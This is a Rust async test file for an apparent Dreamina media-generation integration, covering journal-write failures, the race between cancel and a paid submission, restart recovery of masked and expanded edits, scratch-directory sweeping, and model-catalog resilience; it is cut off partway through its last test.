/// `a_charged_run_whose_query_goes_unanswered_is_asked_again_at_a_low_rate_and_collected`.
#[tokio::test]
async fn journal_write_failure_aborts_before_spending_and_live_observe_download_failure_keeps_node_with_location() {
    let io = mixdog_rt::testing::tokens().durability_io;

    // 1. Dreamina::record_submission write failure aborts before `node run` and discards unrun node.
    let (dir1, cli1, dreamina1) = connected(6).await;
    std::fs::create_dir_all(dir1.path().join("media/dreamina-runs.json")).unwrap();
    let err = generate_image(&dreamina1, json!({ "aspectRatio": "1:1", "resolution": "2K" })).await.unwrap_err();
    assert_eq!(err.code.as_deref(), Some("MEDIA_STORAGE_ERROR"), "{err:?}");
    assert!(!cli1.steps().contains(&"node run".to_owned()), "must not spend when submission journal write fails");
    assert_eq!(deleted_nodes(&cli1).len(), 1, "unrun node must be discarded");

    // 2. MediaJobs::persist_job write failure aborts before invoking Dreamina CLI.
    let (dir2, cli2, dreamina2) = connected(6).await;
    let store2 = Arc::new(MediaStore::new(dir2.path(), io));
    std::fs::create_dir_all(dir2.path().join("media/jobs.json")).unwrap();
    let jobs2 = MediaJobs::new(store2, DreaminaTestGenerator::new(dreamina2), Some(4));
    let started = jobs2
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "blocked jobs journal",
            "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }))
        .await
        .unwrap();
    let failed = settle_job(&jobs2, started["id"].as_str().unwrap()).await;
    assert_eq!(failed["status"], "failed", "{failed}");
    assert_eq!(failed["errorCode"], "MEDIA_STORAGE_ERROR", "{failed}");
    assert!(!cli2.steps().contains(&"node create".to_owned()) && !cli2.steps().contains(&"node run".to_owned()), "must not spend when jobs.json write fails");

    // 3. A live `download_all` failure after submission keeps the canvas node and names its location.
    struct FailStepCli {
        inner: Arc<FakeCli>,
        fail_step: &'static str,
        message: &'static str,
    }
    #[async_trait]
    impl DreaminaCli for FailStepCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            let step = args.iter().take(2).cloned().collect::<Vec<_>>().join(" ");
            if step == self.fail_step {
                self.inner.calls.lock().unwrap().push(args);
                return CliReply {
                    exit: 1,
                    timed_out: false,
                    body: json!({ "ok": false, "error": { "code": 1, "message": self.message } }),
                    output: String::new(),
                };
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let (fail_step, msg) = ("resource download", "download reset");
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let dreamina = stationary(Arc::new(FailStepCli { inner: inner.clone(), fail_step, message: msg }), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let jobs = MediaJobs::new(store, DreaminaTestGenerator::new(dreamina.clone()), Some(4));
    let started = jobs
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "post-submit fail",
            "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }))
        .await
        .unwrap();
    let job_id = started["id"].as_str().unwrap().to_owned();
    let failed = settle_job(&jobs, &job_id).await;
    assert_eq!(failed["status"], "failed", "{failed}");
    let created_call = inner.call_of("node create");
    let created_node = value_of(&created_call, "--node-id");
    let err = failed["error"].as_str().unwrap();
    assert!(
        err.contains(msg) && err.contains("https://dreamina.example/canvas") && err.contains("project-1") && err.contains(created_node),
        "the error must include reason and canvas location: {err}"
    );
    assert!(deleted_nodes(&inner).is_empty(), "remote canvas node must stay alive after submission");
    assert!(dreamina.pending_submissions().await.contains_key(&job_id), "submission record stays for restart recovery");
}

/// Defect 4: `MediaJobs::cancel` and `try_mark_submitted` synchronize under the same `MediaJobs::jobs` lock,
/// so the `cancel()` reply (`canceled: true` vs `alreadySubmitted: true`) always agrees with whether the paid CLI ran.
#[tokio::test]
async fn atomic_cancel_and_submission_always_agree_with_cli_execution() {
    struct GateStepCli {
        inner: Arc<FakeCli>,
        gate_step: &'static str,
        reached: Arc<tokio::sync::Notify>,
        release: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for GateStepCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            let step = args.iter().take(2).cloned().collect::<Vec<_>>().join(" ");
            if step == self.gate_step {
                self.reached.notify_one();
                self.release.notified().await;
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let io = mixdog_rt::testing::tokens().durability_io;

    // Deterministic case 1: cancel arrives before `try_mark_submitted` (during `node confirm`) -> `canceled: true`, no `node run`.
    let dir1 = tempfile::tempdir().unwrap();
    let inner1 = FakeCli::new(6);
    let reached1 = Arc::new(tokio::sync::Notify::new());
    let release1 = Arc::new(tokio::sync::Notify::new());
    let dreamina1 = stationary(
        Arc::new(GateStepCli { inner: inner1.clone(), gate_step: "node confirm", reached: reached1.clone(), release: release1.clone() }),
        dir1.path(),
        io,
    );
    dreamina1.set(&json!({ "connected": true })).await.unwrap();
    let jobs1 = MediaJobs::new(Arc::new(MediaStore::new(dir1.path(), io)), DreaminaTestGenerator::new(dreamina1), Some(4));
    let started1 = jobs1
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "cancel before mark",
            "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }))
        .await
        .unwrap();
    let id1 = started1["id"].as_str().unwrap().to_owned();
    reached1.notified().await;
    let reply1 = jobs1.cancel(&id1).await;
    release1.notify_one();
    let done1 = settle_job(&jobs1, &id1).await;
    assert_eq!(reply1, json!({ "id": id1, "canceled": true }));
    assert_eq!(done1["status"], "canceled", "{done1}");
    assert!(!inner1.steps().contains(&"node run".to_owned()), "CLI must not run when cancel returned canceled: true");

    // Deterministic case 2: cancel arrives right after `try_mark_submitted` (at `node run`) -> `alreadySubmitted: true`, `node run` executes.
    let dir2 = tempfile::tempdir().unwrap();
    let inner2 = FakeCli::new(6);
    let reached2 = Arc::new(tokio::sync::Notify::new());
    let release2 = Arc::new(tokio::sync::Notify::new());
    let dreamina2 = stationary(
        Arc::new(GateStepCli { inner: inner2.clone(), gate_step: "node run", reached: reached2.clone(), release: release2.clone() }),
        dir2.path(),
        io,
    );
    dreamina2.set(&json!({ "connected": true })).await.unwrap();
    let jobs2 = MediaJobs::new(Arc::new(MediaStore::new(dir2.path(), io)), DreaminaTestGenerator::new(dreamina2), Some(4));
    let started2 = jobs2
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "cancel after mark",
            "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }))
        .await
        .unwrap();
    let id2 = started2["id"].as_str().unwrap().to_owned();
    reached2.notified().await;
    let reply2 = jobs2.cancel(&id2).await;
    release2.notify_one();
    let done2 = settle_job(&jobs2, &id2).await;
    assert_eq!(reply2, json!({ "id": id2, "canceled": false, "alreadySubmitted": true }));
    assert_eq!(done2["status"], "failed", "{done2}");
    assert_eq!(done2["errorCode"], MEDIA_ALREADY_SUBMITTED, "{done2}");
    assert!(inner2.steps().contains(&"node run".to_owned()), "CLI must have run when cancel returned alreadySubmitted: true");

    // Concurrent race: cancel racing right after `node confirm` finishes must ALWAYS match whether `node run` ran.
    for round in 0..12 {
        let dir = tempfile::tempdir().unwrap();
        let inner = FakeCli::new(6);
        let confirm_done = Arc::new(tokio::sync::Notify::new());
        struct NotifyAfterConfirm {
            inner: Arc<FakeCli>,
            confirm_done: Arc<tokio::sync::Notify>,
        }
        #[async_trait]
        impl DreaminaCli for NotifyAfterConfirm {
            async fn installed(&self) -> bool {
                true
            }
            async fn install(&self, t: &str, c: &str) -> Result<(), String> {
                self.inner.install(t, c).await
            }
            async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
                let is_confirm = args.starts_with(&["node".to_owned(), "confirm".to_owned()]);
                let reply = self.inner.run(args, timeout, cancel).await;
                if is_confirm {
                    self.confirm_done.notify_one();
                }
                reply
            }
        }
        let dreamina = stationary(Arc::new(NotifyAfterConfirm { inner: inner.clone(), confirm_done: confirm_done.clone() }), dir.path(), io);
        dreamina.set(&json!({ "connected": true })).await.unwrap();
        let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(4));
        let started = jobs
            .start(&json!({
                "lane": DREAMINA_LANE,
                "kind": "image",
                "model": "seedream_4.5",
                "prompt": format!("race {round}"),
                "options": { "aspectRatio": "1:1", "resolution": "2K" }
            }))
            .await
            .unwrap();
        let job_id = started["id"].as_str().unwrap().to_owned();
        confirm_done.notified().await;
        if round % 2 == 1 {
            tokio::task::yield_now().await;
        }
        let reply = jobs.cancel(&job_id).await;
        let settled = settle_job(&jobs, &job_id).await;
        let cli_ran = inner.steps().contains(&"node run".to_owned());
        if cli_ran {
            assert_eq!(reply["canceled"], false, "round {round}: CLI ran so cancel cannot claim canceled: true ({reply}, {settled})");
            if settled["status"] != "done" {
                assert_eq!(reply["alreadySubmitted"], true, "round {round}: CLI ran so cancel must report alreadySubmitted ({reply}, {settled})");
            }
        } else {
            assert_eq!(reply, json!({ "id": job_id, "canceled": true }), "round {round}: CLI did not run so cancel must report canceled: true ({settled})");
            assert_eq!(settled["status"], "canceled", "round {round}: {settled}");
        }
    }
}

/// Defect 5: Persisted `area` edit masks are re-applied cleanly after restart (and cleaned up afterward),
/// and missing `area` masks or `expand` source pictures attach a clear warning instead of silently pretending blending succeeded.
#[tokio::test]
async fn restarted_area_edit_reapplies_persisted_mask_and_missing_source_or_mask_attaches_warning() {
    use base64::Engine as _;
    use image::{DynamicImage, ImageFormat, Rgba, RgbaImage};
    use std::io::Cursor;

    fn solid_png(width: u32, height: u32, color: [u8; 4]) -> Vec<u8> {
        let img = RgbaImage::from_pixel(width, height, Rgba(color));
        let mut out = Vec::new();
        DynamicImage::ImageRgba8(img).write_to(&mut Cursor::new(&mut out), ImageFormat::Png).unwrap();
        out
    }

    fn left_half_mask_png(width: u32, height: u32) -> Vec<u8> {
        let img = RgbaImage::from_fn(width, height, |x, _| if x < width / 2 { Rgba([255, 255, 255, 255]) } else { Rgba([0, 0, 0, 0]) });
        let mut out = Vec::new();
        DynamicImage::ImageRgba8(img).write_to(&mut Cursor::new(&mut out), ImageFormat::Png).unwrap();
        out
    }

    struct PngResultCli {
        inner: Arc<FakeCli>,
        png: Vec<u8>,
        hold_wait: Option<Arc<tokio::sync::Notify>>,
    }
    #[async_trait]
    impl DreaminaCli for PngResultCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["operation".to_owned(), "wait".to_owned()])
                && let Some(notify) = &self.hold_wait
            {
                notify.notify_one();
                std::future::pending::<()>().await;
            }
            if args.starts_with(&["resource".to_owned(), "download".to_owned()]) {
                let resource = args.get(2).cloned().unwrap_or_default();
                let folder = PathBuf::from(value_of(&args, "--output"));
                std::fs::create_dir_all(&folder).unwrap();
                let path = folder.join("result.png");
                std::fs::write(&path, &self.png).unwrap();
                return ok(json!({ "resourceId": resource, "path": path.to_string_lossy(), "size": self.png.len(), "contentType": "image/png" }));
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    struct InlineAcceptVault {
        blobs: Mutex<std::collections::HashMap<String, (mixdog_image_egress::Manifest, Arc<[u8]>)>>,
        next: std::sync::atomic::AtomicU64,
    }
    #[async_trait]
    impl mixdog_core_api::domain::image_supply::ImageSupply for InlineAcceptVault {
        async fn inline(&self, base64: &str) -> Result<mixdog_image_egress::Manifest, mixdog_core_api::domain::image_supply::SupplyError> {
            let bytes: Arc<[u8]> = base64::engine::general_purpose::STANDARD
                .decode(base64)
                .map_err(|_| mixdog_core_api::domain::image_supply::SupplyError::NotAnImage("not base64".into()))?
                .into();
            let key = format!("{:064x}", self.next.fetch_add(1, Ordering::Relaxed));
            let manifest = mixdog_image_egress::Manifest {
                validator_version: 1,
                original: key.clone(),
                name: String::new(),
                encoded_len: bytes.len() as u64,
                outcome: mixdog_image_egress::Outcome::Accepted {
                    kind: mixdog_image_egress::ImageKind::Png,
                    width: 16,
                    height: 16,
                    frames: 1,
                    rendition: None,
                },
            };
            self.blobs.lock().unwrap().insert(key, (manifest.clone(), bytes));
            Ok(manifest)
        }
        async fn stored(&self, id: &str) -> Result<mixdog_image_egress::Manifest, mixdog_core_api::domain::image_supply::SupplyError> {
            self.blobs.lock().unwrap().get(id).map(|(manifest, _)| manifest.clone()).ok_or(mixdog_core_api::domain::image_supply::SupplyError::Missing)
        }
        async fn bytes(
            &self,
            manifest: &mixdog_image_egress::Manifest,
            _: mixdog_image_egress::Choice,
        ) -> Result<Arc<[u8]>, mixdog_core_api::domain::image_supply::SupplyError> {
            self.blobs
                .lock()
                .unwrap()
                .get(&manifest.original)
                .map(|(_, bytes)| bytes.clone())
                .ok_or(mixdog_core_api::domain::image_supply::SupplyError::Missing)
        }
    }
    mixdog_core_api::domain::image_supply::install(Arc::new(InlineAcceptVault {
        blobs: Mutex::new(std::collections::HashMap::new()),
        next: std::sync::atomic::AtomicU64::new(1),
    }));
    let io = mixdog_rt::testing::tokens().durability_io;
    let source_blue = solid_png(16, 16, [0, 0, 255, 255]);
    let model_red = solid_png(16, 16, [255, 0, 0, 255]);
    let mask_b64 = base64::engine::general_purpose::STANDARD.encode(left_half_mask_png(16, 16));

    // Part A: Restarted `area` edit with persisted mask intact blends cleanly and cleans up the pending mask file.
    let dir1 = tempfile::tempdir().unwrap();
    let store1 = Arc::new(MediaStore::new(dir1.path(), io));
    let src1 = store1.save_asset("image", DREAMINA_LANE, "seedream_4.5", "blue", json!({}), "image/png", &source_blue, Default::default()).unwrap();
    let src1_id = src1["id"].as_str().unwrap().to_owned();
    let wait1 = Arc::new(tokio::sync::Notify::new());
    let dreamina1 = stationary(Arc::new(PngResultCli { inner: FakeCli::new(6), png: model_red.clone(), hold_wait: Some(wait1.clone()) }), dir1.path(), io);
    dreamina1.set(&json!({ "connected": true })).await.unwrap();
    let jobs1 = MediaJobs::new(store1, DreaminaTestGenerator::new(dreamina1), Some(4));
    let started1 = jobs1
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "paint red",
            "edit": { "id": "area", "assetId": src1_id, "instruction": "make it red", "mask": mask_b64 }
        }))
        .await
        .unwrap();
    let job1_id = started1["id"].as_str().unwrap().to_owned();
    wait1.notified().await;
    let mask_file = dir1.path().join("media/pending").join(format!("{job1_id}.png"));
    assert!(mask_file.exists(), "area mask must be persisted while job is in flight");

    let restarted1_dreamina = stationary(Arc::new(PngResultCli { inner: FakeCli::new(6), png: model_red.clone(), hold_wait: None }), dir1.path(), io);
    let restarted1_store = Arc::new(MediaStore::new(dir1.path(), io));
    let restarted1_jobs = MediaJobs::new(restarted1_store.clone(), DreaminaTestGenerator::new(restarted1_dreamina), Some(4));
    let done1 = settle_job(&restarted1_jobs, &job1_id).await;
    assert_eq!(done1["status"], "done", "{done1}");
    assert!(done1.get("warning").is_none(), "clean area recovery should have no warning: {done1}");
    let saved1_id = done1["assetId"].as_str().unwrap();
    let (saved1_entry, saved1_bytes) = restarted1_store.read_original(saved1_id, 10_000_000).unwrap().unwrap();
    assert!(saved1_entry.get("warning").is_none(), "{saved1_entry}");
    let blended = image::load_from_memory(&saved1_bytes).unwrap().to_rgba8();
    assert_eq!(blended.get_pixel(2, 8).0, [255, 0, 0, 255], "painted left half must take model output");
    assert_eq!(blended.get_pixel(13, 8).0, [0, 0, 255, 255], "unpainted right half must preserve original blue");
    assert!(!mask_file.exists(), "pending area mask file must be cleaned up when job finishes");

    // Part B: Restarted `area` edit when pending mask file is missing attaches a clear warning.
    let dir2 = tempfile::tempdir().unwrap();
    let store2 = Arc::new(MediaStore::new(dir2.path(), io));
    let src2 = store2.save_asset("image", DREAMINA_LANE, "seedream_4.5", "blue", json!({}), "image/png", &source_blue, Default::default()).unwrap();
    let src2_id = src2["id"].as_str().unwrap().to_owned();
    let wait2 = Arc::new(tokio::sync::Notify::new());
    let dreamina2 = stationary(Arc::new(PngResultCli { inner: FakeCli::new(6), png: model_red.clone(), hold_wait: Some(wait2.clone()) }), dir2.path(), io);
    dreamina2.set(&json!({ "connected": true })).await.unwrap();
    let jobs2 = MediaJobs::new(store2, DreaminaTestGenerator::new(dreamina2), Some(4));
    let started2 = jobs2
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "paint red",
            "edit": { "id": "area", "assetId": src2_id, "instruction": "make it red", "mask": mask_b64 }
        }))
        .await
        .unwrap();
    let job2_id = started2["id"].as_str().unwrap().to_owned();
    wait2.notified().await;
    std::fs::remove_file(dir2.path().join("media/pending").join(format!("{job2_id}.png"))).unwrap();

    let restarted2_dreamina = stationary(Arc::new(PngResultCli { inner: FakeCli::new(6), png: model_red.clone(), hold_wait: None }), dir2.path(), io);
    let restarted2_store = Arc::new(MediaStore::new(dir2.path(), io));
    let restarted2_jobs = MediaJobs::new(restarted2_store.clone(), DreaminaTestGenerator::new(restarted2_dreamina), Some(4));
    let done2 = settle_job(&restarted2_jobs, &job2_id).await;
    assert_eq!(done2["status"], "done", "{done2}");
    assert_eq!(done2["warning"], RECOVERY_AREA_UNBLENDED_WARNING, "{done2}");
    let saved2 = restarted2_store.find_asset_by_job_or_id(done2["assetId"].as_str().unwrap()).unwrap().unwrap();
    assert_eq!(saved2["warning"], RECOVERY_AREA_UNBLENDED_WARNING, "{saved2}");

    // Part C: Restarted `expand` edit when original source picture was deleted attaches a clear warning.
    let dir3 = tempfile::tempdir().unwrap();
    let store3 = Arc::new(MediaStore::new(dir3.path(), io));
    let src3 = store3.save_asset("image", DREAMINA_LANE, "seedream_4.5", "blue", json!({}), "image/png", &source_blue, Default::default()).unwrap();
    let src3_id = src3["id"].as_str().unwrap().to_owned();
    let wait3 = Arc::new(tokio::sync::Notify::new());
    let dreamina3 = stationary(Arc::new(PngResultCli { inner: FakeCli::new(6), png: model_red.clone(), hold_wait: Some(wait3.clone()) }), dir3.path(), io);
    dreamina3.set(&json!({ "connected": true })).await.unwrap();
    let jobs3 = MediaJobs::new(store3.clone(), DreaminaTestGenerator::new(dreamina3), Some(4));
    let started3 = jobs3
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "widen",
            "edit": { "id": "expand", "assetId": src3_id, "ratio": "16:9" }
        }))
        .await
        .unwrap();
    let job3_id = started3["id"].as_str().unwrap().to_owned();
    wait3.notified().await;
    store3.delete_asset(&src3_id).unwrap();

    let restarted3_dreamina = stationary(Arc::new(PngResultCli { inner: FakeCli::new(6), png: model_red, hold_wait: None }), dir3.path(), io);
    let restarted3_store = Arc::new(MediaStore::new(dir3.path(), io));
    let restarted3_jobs = MediaJobs::new(restarted3_store.clone(), DreaminaTestGenerator::new(restarted3_dreamina), Some(4));
    let done3 = settle_job(&restarted3_jobs, &job3_id).await;
    assert_eq!(done3["status"], "done", "{done3}");
    assert_eq!(done3["warning"], RECOVERY_EXPAND_UNBLENDED_WARNING, "{done3}");
    let saved3 = restarted3_store.find_asset_by_job_or_id(done3["assetId"].as_str().unwrap()).unwrap().unwrap();
    assert_eq!(saved3["warning"], RECOVERY_EXPAND_UNBLENDED_WARNING, "{saved3}");
}

/// Defect 6: `ACTIVE_SCRATCH` is process-wide so a second `Dreamina` instance on the same `data_dir`
/// sweeps orphan scratch directories without deleting another instance's live scratch directory.
#[tokio::test]
async fn second_dreamina_instance_sweep_does_not_delete_live_scratch_of_first_instance() {
    struct HoldDownloadCli {
        inner: Arc<FakeCli>,
        reached_download: Arc<tokio::sync::Notify>,
        release_download: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for HoldDownloadCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["resource".to_owned(), "download".to_owned()]) {
                let folder = PathBuf::from(value_of(&args, "--output"));
                std::fs::create_dir_all(&folder).unwrap();
                std::fs::write(folder.join("in-flight.tmp"), b"live").unwrap();
                self.reached_download.notify_one();
                self.release_download.notified().await;
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let scratch_root = dir.path().join("media/dreamina");
    let reached = Arc::new(tokio::sync::Notify::new());
    let release = Arc::new(tokio::sync::Notify::new());
    let dreamina1 =
        stationary(Arc::new(HoldDownloadCli { inner: FakeCli::new(6), reached_download: reached.clone(), release_download: release.clone() }), dir.path(), io);
    dreamina1.set(&json!({ "connected": true })).await.unwrap();

    let run = {
        let dreamina1 = dreamina1.clone();
        tokio::spawn(async move { generate_image(&dreamina1, json!({ "aspectRatio": "1:1", "resolution": "2K" })).await })
    };
    reached.notified().await;

    // Create an unrelated orphan alongside dreamina1's live scratch directory, then sweep from a SECOND Dreamina instance.
    let orphan = scratch_root.join("orphan-from-previous-process");
    std::fs::create_dir_all(&orphan).unwrap();
    std::fs::write(orphan.join("stale.bin"), b"old").unwrap();

    let dreamina2 = stationary(FakeCli::new(6), dir.path(), io);
    dreamina2.sweep_scratch().await;

    assert!(!orphan.exists(), "orphan directory must be swept by second instance");
    let remaining: Vec<PathBuf> = std::fs::read_dir(&scratch_root).unwrap().flatten().map(|e| e.path()).collect();
    assert_eq!(remaining.len(), 1, "first instance's live scratch directory must survive second instance's sweep: {remaining:?}");
    assert!(remaining[0].join("0").join("result").join("in-flight.tmp").exists(), "live scratch contents must remain intact");

    release.notify_one();
    run.await.unwrap().unwrap();
    assert!(std::fs::read_dir(&scratch_root).unwrap().next().is_none(), "live scratch directory is cleaned up once run ends");
}

#[test]
fn append_submission_location_preserves_canvas_location_even_on_500_char_diagnostic() {
    let sub = super::dreamina::DreaminaSubmission {
        kind: "node".into(),
        submit_id: "sub-1".into(),
        project_id: "proj-42".into(),
        node_id: "node_abc".into(),
        output_node_id: None,
        credits: Some(10),
        duration_seconds: None,
        canvas_url: "https://dreamina.capcut.com/canvas/proj-42".into(),
        cutouts: Vec::new(),
        handover: None,
        background_made: false,
        said: None,
        said_at: None,
        items: Vec::new(),
    };
    let long_diagnostic = "x".repeat(500);
    let combined = super::dreamina::append_submission_location(&sub, long_diagnostic);
    assert!(combined.encode_utf16().count() <= 500, "bounded to 500 UTF-16 code units: len={}", combined.encode_utf16().count());
    assert!(combined.contains("https://dreamina.capcut.com/canvas/proj-42"), "must preserve canvas URL: {combined}");
    assert!(combined.contains("node_abc"), "must preserve node id: {combined}");

    let dir = tempfile::tempdir().unwrap();
    let media_dir = dir.path().join("media");
    std::fs::create_dir_all(super::dreamina::submissions_path(&media_dir)).unwrap();
    assert!(super::dreamina::read_journal(&media_dir).is_err(), "journal I/O error must surface Err instead of empty");
}

#[tokio::test]
async fn models_survives_non_auth_voice_list_failure_and_rejects_login_required() {
    struct VoiceFailCli {
        inner: Arc<FakeCli>,
        voice_exit: std::sync::atomic::AtomicI32,
    }
    #[async_trait]
    impl DreaminaCli for VoiceFailCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["voice".to_owned(), "list".to_owned()]) {
                let exit = self.voice_exit.load(Ordering::SeqCst);
                if exit != 0 {
                    return CliReply {
                        exit,
                        timed_out: exit != 11,
                        body: json!({ "ok": false, "error": { "message": "voice service failed" } }),
                        output: String::new(),
                    };
                }
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let cli = Arc::new(VoiceFailCli { inner: FakeCli::new(6), voice_exit: std::sync::atomic::AtomicI32::new(1) });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set_catalog_retry_cooldown(Duration::from_millis(20));
    dreamina.set(&json!({ "connected": true })).await.unwrap();

    // First-load non-auth voice list failure keeps image, video, and reference-capable audio rows, omits unselectable
    // voice-only speech (`legacy_tts`), and surfaces a partial-catalog warning.
    let (rows, warning) = dreamina.models_with_warning().await.expect("catalog should survive non-auth voice list failure");
    assert!(rows.iter().any(|row| row["type"] == "image"), "image rows kept");
    assert!(rows.iter().any(|row| row["type"] == "video"), "video rows kept");
    assert!(rows.iter().any(|row| row["type"] == "audio" && row["model"] == "seed_audio_v1"), "reference-capable speech kept");
    assert!(!rows.iter().any(|row| row["model"] == "legacy_tts"), "voice-only speech omitted until its voices load");
    assert!(warning.is_some(), "incomplete voice load reports a catalog warning");

    // Once voices become available, an open Studio reading `models_with_warning()` triggers background recovery
    // and restores `legacy_tts` with its voices and clears the warning.
    cli.voice_exit.store(0, Ordering::SeqCst);
    let _ = dreamina.models_with_warning().await.unwrap();
    let deadline = tokio::time::Instant::now() + mixdog_testkit::HANG_LIMIT;
    let loaded = loop {
        let (rows, warning) = dreamina.models_with_warning().await.unwrap();
        if warning.is_none() && rows.iter().any(|row| row["model"] == "legacy_tts") {
            break rows;
        }
        assert!(tokio::time::Instant::now() < deadline, "catalog did not recover missing voices automatically");
        tokio::time::sleep(Duration::from_millis(10)).await;
    };
    let loaded_legacy = loaded.iter().find(|row| row["model"] == "legacy_tts").unwrap();
    let expected_voices = loaded_legacy["voices"].clone();
    assert!(expected_voices.as_array().is_some_and(|list| !list.is_empty()));
    let projected = project(&loaded).audio;
    assert_eq!(projected.iter().find(|m| m.id == "legacy_tts").unwrap().controls["voiceRequired"], json!(true));

    // A later transient voice-list failure preserves the previously known voices with no warning.
    cli.voice_exit.store(1, Ordering::SeqCst);
    let refreshed = dreamina.refresh_models().await.expect("transient voice failure should keep known voices");
    let preserved_legacy = refreshed.iter().find(|row| row["model"] == "legacy_tts").unwrap();
    assert_eq!(preserved_legacy["voices"], expected_voices, "transient voice failure must not strip known voices");
    assert!(dreamina.models_with_warning().await.unwrap().1.is_none(), "preserved voices leave no warning");

    // Login-required voice list failure still fails the catalog with MEDIA_AUTH_REJECTED.
    cli.voice_exit.store(11, Ordering::SeqCst);
    let failure = dreamina.refresh_models().await.unwrap_err();
    assert_eq!(failure.code.as_deref(), Some("MEDIA_AUTH_REJECTED"));
}

#[tokio::test]
async fn models_keeps_surviving_kinds_on_partial_failure_and_fails_when_all_or_auth_fail() {
    struct PartialModelListCli {
        inner: Arc<FakeCli>,
        // Map of kind -> exit code (0 means delegate to inner).
        kind_exits: Mutex<std::collections::HashMap<String, i32>>,
    }
    #[async_trait]
    impl DreaminaCli for PartialModelListCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["model".to_owned(), "list".to_owned()])
                && let Some(kind) = args.iter().skip_while(|a| *a != "--type").nth(1)
            {
                let exit = self.kind_exits.lock().unwrap().get(kind).copied().unwrap_or(0);
                if exit != 0 {
                    return CliReply {
                        exit,
                        timed_out: false,
                        body: json!({ "ok": false, "error": { "message": format!("{kind} list failed") } }),
                        output: String::new(),
                    };
                }
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let cli = Arc::new(PartialModelListCli { inner: FakeCli::new(6), kind_exits: Mutex::new([("audio".to_owned(), 1)].into_iter().collect()) });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();

    // First load with one kind failing transiently: surviving image and video rows still load.
    let rows = dreamina.models().await.expect("surviving kinds should load");
    assert!(rows.iter().any(|row| row["type"] == "image"));
    assert!(rows.iter().any(|row| row["type"] == "video"));
    assert!(!rows.iter().any(|row| row["type"] == "audio"));

    // After a full load succeeds, a later partial refresh failure preserves the previously known kind instead of dropping it.
    cli.kind_exits.lock().unwrap().clear();
    let full = dreamina.refresh_models().await.expect("all kinds should load");
    assert!(full.iter().any(|row| row["type"] == "audio"));

    *cli.kind_exits.lock().unwrap() = [("audio".to_owned(), 1)].into_iter().collect();
    let preserved = dreamina.refresh_models().await.expect("partial refresh should preserve prior audio rows");
    assert!(preserved.iter().any(|row| row["type"] == "image"));
    assert!(preserved.iter().any(|row| row["type"] == "video"));
    assert!(preserved.iter().any(|row| row["type"] == "audio"), "known audio rows must not disappear on transient refresh failure");

    // All kinds fail: catalog returns Err.
    *cli.kind_exits.lock().unwrap() = [("image".to_owned(), 1), ("video".to_owned(), 1), ("audio".to_owned(), 1)].into_iter().collect();
    let failure = dreamina.refresh_models().await.unwrap_err();
    assert_eq!(failure.code, None);
    assert!(failure.message.as_deref().is_some_and(|m| m.contains("list failed")), "{failure:?}");

    // Any kind failing with EXIT_LOGIN_REQUIRED fails the whole catalog with MEDIA_AUTH_REJECTED.
    *cli.kind_exits.lock().unwrap() = [("audio".to_owned(), 11)].into_iter().collect();
    let failure = dreamina.refresh_models().await.unwrap_err();
